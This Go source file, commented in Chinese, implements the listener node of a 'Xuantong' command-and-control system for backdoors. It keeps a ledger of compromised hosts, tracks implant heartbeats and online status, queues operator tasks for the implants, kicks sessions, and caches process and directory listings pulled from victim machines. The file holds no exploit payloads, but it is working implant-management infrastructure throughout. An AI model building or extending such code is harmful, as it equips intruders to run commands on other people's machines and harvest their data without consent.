// Package main 是玄同 TCP 监听器节点（kind=listener，spec=tcp/v1）。
//
// 它把 master 的 gRPC 控制面（xuantong/sdk/listenerworker）与 XTLP/1 数据面
// （xuantong/tcpproto）接在一起：
//
//	master ──gRPC 7970──▶ 本进程 ──TCP 27901 (XTLP/1, AES-256-GCM)──▶ 后门
//
// 节点自治：主机台账、任务队列、目录/进程缓存、会话在线判定全部在本地内存里；
// master 只在操作员交互时按需拨号，平时不保持连接。
package main

import (
	"encoding/json"
	"fmt"
	"sort"
	"strconv"
	"strings"
	"sync"
	"time"

	"google.golang.org/protobuf/proto"

	pb "xuantong/sdk/proto"
	"xuantong/tcpproto"
)

// 台账与队列的口径。
const (
	// maxQueuePerHost 是单台主机的待执行任务上限（与内置监听器参考实现一致）。
	// 队列满时 SendCommand 返回业务失败并留痕，不静默丢弃。
	maxQueuePerHost = 50
	// defaultSleepSeconds 是后门未自报心跳间隔时的缺省值。
	defaultSleepSeconds = 5
	// minOnlineWindow 是在线判定窗口的下限：心跳 5 秒的后门不应因为一次抖动
	// 就被判离线（窗口 = max(3×sleep, 60s)）。
	minOnlineWindow = 60 * time.Second
	// summaryRunes 是任务摘要的展示长度。
	summaryRunes = 200
	// maxResultBytes 是单条任务结果正文的存储上限（超出截断并加尾标）。
	maxResultBytes = 512 << 10
	// maxProcessSnapshotBytes 是**每台主机**进程快照缓存的字节上限。
	//
	// 为什么必须有上限：0xA2 v2 快照随进程数线性增长（一台跑了 240 个进程的机
	// 器约 40 KB，几百进程的服务器可达数百 KB）。这份缓存按主机常驻内存，且
	// 每次 0xA2 结果回写都整份覆盖——不设上限时，一台大主机就能让节点内存随
	// 心跳频次单调增长。平台内置实现正是漏了这一步，其持久化日志涨到过 300 MB
	// 量级。
	//
	// 取值 1 MiB：足够容纳数千进程的完整快照（实测 Windows 200 进程约 30 KB），
	// 又不会让几十台主机的台账撑爆节点。超限时按条目裁剪而不是整份丢弃——宁可
	// 给操作员一份「前 N 条」也不给「没有快照」。
	maxProcessSnapshotBytes = 1 << 20
	// maxDirCacheBytes 是每台主机目录清单缓存的字节上限。
	//
	// 与进程快照同理：大目录（数万文件）的清单同样常驻内存。取 4 MiB 是因为
	// 目录清单要供前端整页渲染，裁得太狠会让操作员看不到后半段。
	maxDirCacheBytes = 4 << 20
)

// session 是一条后门连接的内存状态。
type session struct {
	// id 是监听器在握手时分配的会话标识（32 位十六进制）。
	id string
	// conn 是底层连接；非 nil 时才能被 kick 或用于写帧。
	conn connCloser
	// remote 是对端地址（日志展示）。
	remote string
	// since 是本次连接建立时间。
	since time.Time
	// lastSeen 是最近一次收到该连接任何帧的时间。
	lastSeen time.Time
	// sleepSeconds 是后门自报的心跳间隔。
	sleepSeconds int
}

// connCloser 抽出 net.Conn 里需要的那一小部分，便于测试注入。
type connCloser interface {
	Close() error
}

// window 返回在线判定窗口：max(3×sleep, 60s)。
func (s *session) window() time.Duration {
	sleep := s.sleepSeconds
	if sleep <= 0 {
		sleep = defaultSleepSeconds
	}
	w := time.Duration(3*sleep) * time.Second
	if w < minOnlineWindow {
		w = minOnlineWindow
	}
	return w
}

// online 判断会话是否仍然在线（心跳未过期）。
func (s *session) online(now time.Time) bool {
	if s == nil {
		return false
	}
	return now.Sub(s.lastSeen) <= s.window()
}

// taskRecord 是任务队列里的一条记录。
//
// content 保存**原始字节**（原样送达后门）；summary 是脱敏后的展示文本
// （任务日志、GetTaskResults 的 content 字段）。token 是结果回写令牌，
// 按 (host_id, token) 精确匹配。
type taskRecord struct {
	id        string
	typ       string
	content   []byte
	summary   string
	operator  string
	at        int64
	token     int64
	result    string
	status    uint8
	hasResult bool
	delivered bool
}

// hostState 是一台受控主机的内存台账。
type hostState struct {
	info *pb.HostInfoMsg
	// dirCache 是 0xA4 的目录清单缓存：路径 → [][]string 的 JSON 文本。
	dirCache map[string]string
	// dirCacheBytes 是 dirCache 全部值的字节总数，用于 enforcement
	// （见 maxDirCacheBytes）。不维护它就只能每次遍历求和，代价随目录数增长。
	dirCacheBytes int
	tasks         []*taskRecord
	// firstSeen 是首次上线时间（仅供台账内部排序兜底）。
	//
	// 它**不是** HostInfoMsg.alive_time 的来源：平台口径的 alive_time 是「最近
	// 一次心跳时间」（httplisten/v2.go:330 每次 alive 都刷新），用首次上线时间
	// 填它会让主机详情页的「最后心跳」永远停在第一次上线的那一刻。
	firstSeen time.Time
	// lastSeen 是最近一次收到该主机任何帧的时间；会话断开后仍保留，
	// 保证离线主机在列表里的位置反映「最后一次活跃」而不是「最后一条记录写入」。
	lastSeen time.Time
	session  *session
}

// ledger 是节点的主机台账 + 任务队列。所有方法并发安全。
type ledger struct {
	mu    sync.Mutex
	hosts map[string]*hostState
	// lastToken 保证任务令牌严格递增且唯一（见 nextToken）。
	lastToken int64
	started   time.Time
}

// newLedger 构造空台账。
func newLedger() *ledger {
	return &ledger{hosts: make(map[string]*hostState), started: time.Now()}
}

// upsertHost 用后门上报的主机信息登记/更新台账，并绑定会话。
//
// 同一 beacon_id 重复上线视为「同一台主机的新会话」：主机记录、任务队列、
// 备注与目录缓存都保留，只刷新会话与主机字段。
//
// 返回**被替换掉的旧会话**（没有则 nil）：调用方要靠它把旧连接顶掉。
// 旧会话必须在 upsertHost 之前取出——本方法会直接覆盖 hs.session，
// 事后再取就只会拿到新会话自己，旧连接就顶不掉了。
func (l *ledger) upsertHost(h tcpproto.HostInfo, sess *session) *session {
	l.mu.Lock()
	defer l.mu.Unlock()
	now := time.Now()
	hs := l.hosts[h.BeaconID]
	if hs == nil {
		hs = &hostState{info: &pb.HostInfoMsg{Id: h.BeaconID}, firstSeen: now, dirCache: map[string]string{}}
		l.hosts[h.BeaconID] = hs
	}
	if hs.dirCache == nil {
		hs.dirCache = map[string]string{}
	}
	remark := hs.info.Remark
	applyHostInfo(hs.info, h)
	// 备注由操作员维护：已有备注优先，后门自报的空备注不得把它冲掉。
	if remark != "" {
		hs.info.Remark = remark
	}
	// alive_time 是「最近一次心跳时间」，上线这一刻也算一次心跳。此后每次
	// POLL / PING / 结果回写都会经 touch 刷新它（见 touch 的说明）。
	hs.info.AliveTime = now.Unix()
	var old *session
	if sess != nil {
		old = hs.session
		hs.session = sess
		hs.lastSeen = sess.lastSeen
	}
	return old
}

// applyHostInfo 把后门上报的主机字段写进 HostInfoMsg（备注与会话状态除外）。
func applyHostInfo(dst *pb.HostInfoMsg, src tcpproto.HostInfo) {
	if src.BeaconID != "" {
		dst.Id = src.BeaconID
	}
	dst.Hostname = src.Hostname
	dst.Username = src.Username
	dst.OsVersion = src.OsVersion
	dst.OsType = src.OsType
	dst.Cpu = src.Cpu
	dst.LocalIp = src.LocalIP
	dst.RemoteIp = src.RemoteIP
	dst.CodeType = src.CodeType
	dst.SleepTime = src.SleepTime
	dst.CurrentProcess = src.CurrentProcess
	// caps 原样透传：master 据此 fail-closed 门控任务类型。
	dst.Caps = src.Caps
	// 备注只在后门首次上报时作为初始值；空值不覆盖操作员已写的备注。
	if src.Remark != "" && dst.Remark == "" {
		dst.Remark = src.Remark
	}
}

// bindSession 把一条新会话挂到主机上。
//
// 新连接上线时，把**所有**未回结果的任务重新置为未送达，等新连接重新领取。
//
// 必须无条件重置：旧会话断开时 clearSession 会把会话摘掉，此后新连接进来时
// 「旧会话」已经是 nil——只按「旧会话是否存在」重置的话，那些在断链瞬间还没
// 回结果的任务会永远停在「执行中」，并一直占着队列槽位（上限 50 条），
// 攒满后 SendCommand 直接回「任务队列已满」。
//
// 语义是「至少一次」：结果没回来的任务会被重新派发，可能重复执行一次。
func (l *ledger) bindSession(hostID string, sess *session) {
	l.mu.Lock()
	defer l.mu.Unlock()
	hs := l.hosts[hostID]
	if hs == nil {
		return
	}
	hs.session = sess
	for _, t := range hs.tasks {
		if !t.hasResult {
			t.delivered = false
		}
	}
}

// clearSession 断开主机会话（只清匹配的那一条，避免新旧连接互相顶掉）。
func (l *ledger) clearSession(hostID, sessionID string) {
	l.mu.Lock()
	defer l.mu.Unlock()
	hs := l.hosts[hostID]
	if hs == nil || hs.session == nil {
		return
	}
	if hs.session.id != sessionID {
		return
	}
	hs.lastSeen = hs.session.lastSeen
	hs.session = nil
}

// markOffline 把主机标记为离线（会话断开时调用；在线判定仍以会话状态为准，
// 这里只保证断开后 GetHostInfo 立刻反映 offline）。
func (l *ledger) markOffline(hostID string) {
	l.mu.Lock()
	defer l.mu.Unlock()
	if hs := l.hosts[hostID]; hs != nil {
		hs.info.Online = false
	}
}

// touch 刷新会话最近活跃时间、后门自报的心跳间隔与主机的「最后心跳」。
//
// HostInfoMsg.alive_time 必须**每次心跳都刷新**为当前 Unix 秒：平台内置监听器
// 的口径是「最近一次 alive 的时间」（httplisten/v2.go:330），控制台主机列表的
// 「最后心跳」与排序都直接读它。只在首次上线写一次会让跑了几天的主机显示成
// 「最后心跳 = 第一次上线」，离线后也无法反映真实的下线时刻。
func (l *ledger) touch(hostID, sessionID string, sleepSeconds int) bool {
	l.mu.Lock()
	defer l.mu.Unlock()
	hs := l.hosts[hostID]
	if hs == nil || hs.session == nil || hs.session.id != sessionID {
		return false
	}
	now := time.Now()
	hs.session.lastSeen = now
	hs.session.sleepSeconds = sleepSeconds
	hs.lastSeen = now
	hs.info.SleepTime = fmt.Sprintf("%d", sleepSeconds)
	hs.info.AliveTime = now.Unix()
	hs.info.Online = true
	return true
}

// hostOnline 判断主机是否在线（节点侧会话状态，不看 master 能否拨通）。
func (l *ledger) hostOnline(hs *hostState, now time.Time) bool {
	return hs.session.online(now)
}

// kick 关闭指定主机的当前会话，返回被踢掉的会话标识。
func (l *ledger) kick(hostID string) (string, error) {
	l.mu.Lock()
	hs := l.hosts[hostID]
	var sess *session
	if hs != nil {
		sess = hs.session
	}
	l.mu.Unlock()
	if sess == nil {
		return "", fmt.Errorf("主机 %s 没有在线会话", hostID)
	}
	if sess.conn != nil {
		_ = sess.conn.Close()
	}
	return sess.id, nil
}

// listHosts 返回全部主机快照（在线 + 离线历史），按最近心跳倒序、同刻按 id 正序。
func (l *ledger) listHosts() []*pb.HostInfoMsg {
	l.mu.Lock()
	defer l.mu.Unlock()
	now := time.Now()
	type entry struct {
		info *pb.HostInfoMsg
		seen time.Time
		id   string
	}
	entries := make([]entry, 0, len(l.hosts))
	for id, hs := range l.hosts {
		hs.info.Online = l.hostOnline(hs, now)
		seen := hs.lastSeen
		if seen.IsZero() {
			seen = hs.firstSeen
		}
		entries = append(entries, entry{info: cloneHostInfo(hs.info), seen: seen, id: id})
	}
	sort.Slice(entries, func(i, j int) bool {
		if !entries[i].seen.Equal(entries[j].seen) {
			return entries[i].seen.After(entries[j].seen)
		}
		return entries[i].id < entries[j].id
	})
	out := make([]*pb.HostInfoMsg, 0, len(entries))
	for _, e := range entries {
		out = append(out, e.info)
	}
	return out
}

// getHost 返回单台主机的详情快照；不存在返回 (nil, false)。
func (l *ledger) getHost(hostID string) (*pb.HostInfoMsg, bool) {
	l.mu.Lock()
	defer l.mu.Unlock()
	hs := l.hosts[hostID]
	if hs == nil {
		return nil, false
	}
	hs.info.Online = l.hostOnline(hs, time.Now())
	return cloneHostInfo(hs.info), true
}

// hostView 返回主机视图（status/sessions 控制台命令与 HostCommand 的 HostView 用）。
func (l *ledger) hostView(hostID string) (hostSummary, bool) {
	l.mu.Lock()
	defer l.mu.Unlock()
	hs := l.hosts[hostID]
	if hs == nil {
		return hostSummary{}, false
	}
	now := time.Now()
	sum := hostSummary{
		ID:           hs.info.GetId(),
		Hostname:     hs.info.GetHostname(),
		Username:     hs.info.GetUsername(),
		OS:           hs.info.GetOsType(),
		Arch:         hs.info.GetCpu(),
		Caps:         hs.info.GetCaps(),
		Remark:       hs.info.GetRemark(),
		Online:       hs.session.online(now),
		PendingTasks: pendingCount(hs),
	}
	if hs.session != nil {
		sum.SessionID = hs.session.id
		sum.Remote = hs.session.remote
		sum.LastSeen = hs.session.lastSeen
		sum.SleepSeconds = hs.session.sleepSeconds
	}
	return sum, true
}

// hostSummary 是控制台与主机指令用到的只读主机视图。
type hostSummary struct {
	ID       string
	Hostname string
	Username string
	OS       string
	Arch     string
	Caps     string
	Remark   string
	Online   bool
	// PendingTasks 是尚未回结果的任务数（队列占用）。
	PendingTasks int
	SessionID    string
	Remote       string
	LastSeen     time.Time
	SleepSeconds int
}

// enqueue 把一条任务原样入队，返回稳定任务标识。
//
// content 原样保存（不解析、不截断、不改写）；summary 走 tcpproto.Summarize
// 脱敏，只用于展示。队列按「未取回结果的任务数」计上限。
func (l *ledger) enqueue(hostID, typ string, content []byte, operator string) (string, error) {
	l.mu.Lock()
	defer l.mu.Unlock()
	hs := l.hosts[hostID]
	if hs == nil {
		return "", fmt.Errorf("主机不存在")
	}
	if !hs.session.online(time.Now()) {
		// 通道没有活动会话时任务不可能送达：入队只会让操作员看到永远「排队中」
		// 的假状态。规范要求这种情形返回业务失败（ok=false），不是 gRPC 错误。
		return "", fmt.Errorf("主机离线：后门未连接或心跳已过期，任务未入队")
	}
	pending := 0
	for _, t := range hs.tasks {
		if !t.hasResult {
			pending++
		}
	}
	if pending >= maxQueuePerHost {
		return "", fmt.Errorf("任务队列已满（上限 %d 条，等待后门取走）", maxQueuePerHost)
	}
	id, err := tcpproto.NewTaskID()
	if err != nil {
		return "", fmt.Errorf("生成任务标识失败：%w", err)
	}
	t := &taskRecord{
		id:       id,
		typ:      strings.TrimSpace(typ),
		content:  append([]byte(nil), content...),
		summary:  tcpproto.Summarize(typ, content, summaryRunes),
		operator: operator,
		at:       time.Now().Unix(),
		token:    l.nextToken(),
	}
	hs.tasks = append(hs.tasks, t)
	return id, nil
}

// nextToken 生成严格递增的唯一任务令牌。调用方必须持 l.mu。
//
// 不能直接用 time.Now().UnixNano()：Windows 与部分虚拟化环境的时钟分辨率粗到
// 同一批 SendCommand 会拿到相同纳秒值。令牌重复会让后门按 (host_id, token)
// 回写结果时落到同一条任务上——先回的被后回的覆盖，另一条永远停在「排队中」。
func (l *ledger) nextToken() int64 {
	token := time.Now().UnixNano()
	if token <= l.lastToken {
		token = l.lastToken + 1
	}
	l.lastToken = token
	return token
}

// takeTask 取一条尚未送达的任务（按入队顺序），没有则返回 nil。
//
// 0x001 / 0xA2 这类内容为空的任务照样送达——按 delivered 标记推进，不看内容。
func (l *ledger) takeTask(hostID string) *tcpproto.Task {
	l.mu.Lock()
	defer l.mu.Unlock()
	hs := l.hosts[hostID]
	if hs == nil {
		return nil
	}
	for _, t := range hs.tasks {
		if t.hasResult || t.delivered {
			continue
		}
		t.delivered = true
		return &tcpproto.Task{ID: t.id, Type: t.typ, Token: t.token, Content: append([]byte(nil), t.content...)}
	}
	return nil
}

// 结果回写返回码。
const (
	// resultAccepted 表示结果已写入对应任务。
	resultAccepted uint8 = 0
	// resultTokenMismatch 表示令牌对不上（任务已被清空或不是本节点下发的）。
	resultTokenMismatch uint8 = 1
	// resultHostUnknown 表示主机不存在。
	resultHostUnknown uint8 = 2
)

// writeResult 按 (host_id, token) 精确回写结果，并顺带更新进程/目录缓存。
func (l *ledger) writeResult(hostID string, res tcpproto.Result) uint8 {
	l.mu.Lock()
	hs := l.hosts[hostID]
	l.mu.Unlock()
	if hs == nil {
		return resultHostUnknown
	}

	// 带外数据先落缓存：即使任务记录已被清空，进程/目录快照仍然有价值。
	if proc, ok := res.Extras[tcpproto.ExtraProcess]; ok && len(proc) > 0 {
		l.cacheProcess(hostID, proc)
	}
	if dir, ok := res.Extras[tcpproto.ExtraDir]; ok && len(dir) > 0 {
		l.cacheDir(hostID, dir)
	}

	l.mu.Lock()
	defer l.mu.Unlock()
	hs = l.hosts[hostID]
	if hs == nil {
		return resultHostUnknown
	}
	for _, t := range hs.tasks {
		if t.token != res.Token {
			continue
		}
		// 后门输出可能是 GBK（中文 Windows），必须转成合法 UTF-8 才能进 proto string。
		t.result = truncateResult(decodeText(res.Output), res.Status)
		t.status = res.Status
		t.hasResult = true
		return resultAccepted
	}
	return resultTokenMismatch
}

// truncateResult 截断超大结果并说明截断原因。
func truncateResult(s string, status uint8) string {
	if status == tcpproto.StatusUnsupported && strings.TrimSpace(s) == "" {
		s = tcpproto.UnsupportedNotice
	}
	if len(s) <= maxResultBytes {
		return s
	}
	return s[:maxResultBytes] + "\n…（结果超长，已截断）"
}

// cacheProcess 写入 0xA2 v2 进程快照。
//
// 快照必须先归一成合法 UTF-8 再进 proto string：proto 的 string 字段不允许
// 非法 UTF-8，一个坏字节会让整个 ListHosts / GetHostInfo 序列化失败——
// master 那边表现为「节点故障」，一次坏快照就能把活节点标成死的。
// 中文 Windows 的进程名是 GBK，这里按 GB18030 解回 UTF-8（与任务结果正文
// 同一口径）。
func (l *ledger) cacheProcess(hostID string, snapshot []byte) {
	text := decodeText(snapshot)
	// 超限时按条目裁剪（见 maxProcessSnapshotBytes 的说明）：
	// 保留完整条目直到逼近上限，末尾标注被裁掉的条数。
	text = trimProcessSnapshot(text, maxProcessSnapshotBytes)
	l.mu.Lock()
	defer l.mu.Unlock()
	hs := l.hosts[hostID]
	if hs == nil {
		return
	}
	hs.info.ProcessJson = text
	hs.info.ProcessAt = time.Now().UnixMilli()
}

// trimProcessSnapshot 把超限的进程快照按条目裁到上限之内。
//
// 快照形状是 0xA2 v2 的 {"version":2,...,"entries":[{...},...]}。裁剪必须
// 保持**合法 JSON**：proto string 里放截断的半个对象会让 master 的解析报错，
// 比没有快照更糟。解析失败或未超限时原样返回——这里的职责只是兜住内存，
// 不该因为形状不认识就把一份好快照丢掉。
func trimProcessSnapshot(text string, limit int) string {
	if len(text) <= limit {
		return text
	}
	var doc struct {
		Version   int               `json:"version"`
		Generated int64             `json:"generated_at"`
		Total     int               `json:"total"`
		Entries   []json.RawMessage `json:"entries"`
	}
	if err := json.Unmarshal([]byte(text), &doc); err != nil || len(doc.Entries) == 0 {
		// 不认识形状（或没有条目）：退回整串截断并加说明，至少不撑内存。
		return text[:limit] + "\n…（进程快照超长，已截断）"
	}
	keep := doc.Entries
	size := 0
	cut := 0
	for i, e := range keep {
		// 每条至少算 1 字节，防止空条目把循环拖成无限。
		step := len(e) + 1
		if size+step > limit {
			cut = len(keep) - i
			keep = keep[:i]
			break
		}
		size += step
	}
	trimmed := struct {
		Version   int               `json:"version"`
		Generated int64             `json:"generated_at"`
		Total     int               `json:"total"`
		Entries   []json.RawMessage `json:"entries"`
		Truncated int               `json:"truncated"`
	}{doc.Version, doc.Generated, doc.Total, keep, cut}
	raw, err := json.Marshal(trimmed)
	if err != nil {
		return text[:limit] + "\n…（进程快照超长，已截断）"
	}
	return string(raw)
}

// cacheDir 写入 0xA4 目录清单缓存。
//
// 缓存形状与 master 的目录视图契约一致：content = [ 目录项..., 文件项... ]，
// 每一项是 "名称*大小*权限" 的字符串（master 侧按 * 切成三列渲染）。后门上报的是
// 结构化条目 [名称, 大小, 类型, 修改时间, 权限]，这里做一次形状转换——
// 规范只要求 content 是 [][]string 的 JSON，具体列语义由 master 消费，
// 因此必须按它真正在用的形状给。
func (l *ledger) cacheDir(hostID string, payload []byte) {
	listing, err := tcpproto.DecodeDir(payload)
	if err != nil {
		return
	}
	entries := normalizeDirEntries(listing.Entries)
	dirs := make([]string, 0, len(entries))
	files := make([]string, 0, len(entries))
	for _, row := range entries {
		name := ""
		size := ""
		kind := "file"
		perm := ""
		if len(row) > 0 {
			name = row[0]
		}
		if len(row) > 1 {
			// 后门上报的是字节数；master 的目录视图要人类可读串（"2.72 KB"）。
			if n, err := strconv.ParseInt(strings.TrimSpace(row[1]), 10, 64); err == nil {
				size = formatSize(n)
			} else {
				size = row[1]
			}
		}
		if len(row) > 2 {
			kind = row[2]
		}
		if len(row) > 4 {
			perm = row[4]
		}
		line := name + "*" + size + "*" + perm
		if kind == "dir" {
			dirs = append(dirs, line)
			continue
		}
		files = append(files, line)
	}
	raw, err := json.Marshal([][]string{dirs, files})
	if err != nil {
		return
	}
	// 超限的单个目录清单不进缓存：存一份被截断的清单会让前端渲染出**错误**
	// 的目录（少列文件比列错更危险），不如不缓存、由 GetFileDir 如实返回
	// 「缓存未命中」。前端会重新拉取，届时仍超限则再次未命中——这是可预期的
	// 降级，不是静默错误。
	if len(raw) > maxDirCacheBytes {
		return
	}
	l.mu.Lock()
	defer l.mu.Unlock()
	hs := l.hosts[hostID]
	if hs == nil {
		return
	}
	if hs.dirCache == nil {
		hs.dirCache = map[string]string{}
	}
	// 同一路径重复缓存时，增量只算差值（旧值先退出统计）。
	if old, ok := hs.dirCache[listing.Path]; ok {
		hs.dirCacheBytes -= len(old)
	}
	// 每台主机的目录缓存总量也要有上限：单条清单够了，但主机的目录缓存是
	// 按路径累积的（每个访问过的目录一条），浏览过的目录越多，占用越大。
	// 超限时逐条淘汰（map 无序，具体淘汰哪条不影响正确性——缓存未命中时
	// GetFileDir 会如实返回，由前端重新拉取）。
	for len(hs.dirCache) > 0 && hs.dirCacheBytes+len(raw) > maxDirCacheBytes {
		for k, v := range hs.dirCache {
			delete(hs.dirCache, k)
			hs.dirCacheBytes -= len(v)
			break
		}
	}
	hs.dirCache[listing.Path] = string(raw)
	hs.dirCacheBytes += len(raw)
}

// getDir 读目录缓存；缓存不存在返回 ok=false（不伪造空目录）。
func (l *ledger) getDir(hostID, path string) (string, bool) {
	l.mu.Lock()
	defer l.mu.Unlock()
	hs := l.hosts[hostID]
	if hs == nil {
		return "", false
	}
	content, ok := hs.dirCache[path]
	if !ok {
		return "", false
	}
	return content, true
}

// results 按查询条件返回任务结果：时间倒序、同秒按 id 倒序。
func (l *ledger) results(q taskQuery) ([]*pb.TaskResult, bool) {
	l.mu.Lock()
	defer l.mu.Unlock()
	hs := l.hosts[q.hostID]
	if hs == nil {
		return nil, false
	}
	items := make([]*pb.TaskResult, 0, len(hs.tasks))
	for _, t := range hs.tasks {
		if q.taskID != "" && t.id != q.taskID {
			continue
		}
		if q.typ != "" && !strings.EqualFold(t.typ, q.typ) {
			continue
		}
		if q.timeFrom > 0 && t.at < q.timeFrom {
			continue
		}
		if q.timeTo > 0 && t.at > q.timeTo {
			continue
		}
		items = append(items, &pb.TaskResult{
			Id:       t.id,
			Type:     t.typ,
			Content:  t.summary,
			Result:   pendingText(t),
			Time:     t.at,
			Username: t.operator,
		})
	}
	sort.Slice(items, func(i, j int) bool {
		if items[i].Time != items[j].Time {
			return items[i].Time > items[j].Time
		}
		return items[i].Id > items[j].Id
	})
	return items, true
}

// pendingText 返回任务结果正文：未回结果时给可读的排队说明。
func pendingText(t *taskRecord) string {
	if t.hasResult {
		return t.result
	}
	if t.delivered {
		return "执行中：后门已取走任务，等待结果回写"
	}
	return "排队中：等待后门取走"
}

// clearResults 清空某台主机的任务记录。
func (l *ledger) clearResults(hostID string) bool {
	l.mu.Lock()
	defer l.mu.Unlock()
	hs := l.hosts[hostID]
	if hs == nil {
		return false
	}
	hs.tasks = nil
	return true
}

// removeHost 移除主机记录（含会话与任务）。
func (l *ledger) removeHost(hostID string) bool {
	l.mu.Lock()
	hs := l.hosts[hostID]
	delete(l.hosts, hostID)
	l.mu.Unlock()
	if hs == nil {
		return false
	}
	if hs.session != nil && hs.session.conn != nil {
		_ = hs.session.conn.Close()
	}
	return true
}

// setRemark 修改备注（空串表示清空）。
func (l *ledger) setRemark(hostID, remark string) bool {
	l.mu.Lock()
	defer l.mu.Unlock()
	hs := l.hosts[hostID]
	if hs == nil {
		return false
	}
	hs.info.Remark = remark
	return true
}

// stats 返回在线主机数与待执行任务数。
func (l *ledger) stats() (hosts int64, tasks int64) {
	l.mu.Lock()
	defer l.mu.Unlock()
	now := time.Now()
	for _, hs := range l.hosts {
		if hs.session.online(now) {
			hosts++
		}
		for _, t := range hs.tasks {
			if !t.hasResult {
				tasks++
			}
		}
	}
	return hosts, tasks
}

// sessions 返回全部会话快照（控制台 sessions 命令用）。
func (l *ledger) sessions() []hostSummary {
	l.mu.Lock()
	defer l.mu.Unlock()
	now := time.Now()
	out := make([]hostSummary, 0, len(l.hosts))
	for id, hs := range l.hosts {
		sum := hostSummary{
			ID:           id,
			Hostname:     hs.info.GetHostname(),
			Online:       hs.session.online(now),
			PendingTasks: pendingCount(hs),
		}
		if hs.session != nil {
			sum.SessionID = hs.session.id
			sum.Remote = hs.session.remote
			sum.LastSeen = hs.session.lastSeen
			sum.SleepSeconds = hs.session.sleepSeconds
		}
		out = append(out, sum)
	}
	sort.Slice(out, func(i, j int) bool { return out[i].ID < out[j].ID })
	return out
}

// pendingCount 返回尚未回结果的任务数。调用方须持锁或持有稳定快照。
func pendingCount(hs *hostState) int {
	n := 0
	for _, t := range hs.tasks {
		if !t.hasResult {
			n++
		}
	}
	return n
}

// taskQuery 是 GetTaskResults 的过滤条件。
type taskQuery struct {
	hostID   string
	taskID   string
	typ      string
	timeFrom int64
	timeTo   int64
}

// cloneHostInfo 深拷贝一条主机记录：调用方（master RPC）持有返回值期间，
// 台账可能被会话线程改写，不能把内部指针直接递出去。
//
// 用 proto.Clone 而不是结构体赋值：消息里内嵌了 protobuf 的内部锁状态，
// 复制锁值是未定义行为（go vet 也会直接报错）。
func cloneHostInfo(src *pb.HostInfoMsg) *pb.HostInfoMsg {
	if src == nil {
		return nil
	}
	return proto.Clone(src).(*pb.HostInfoMsg)
}
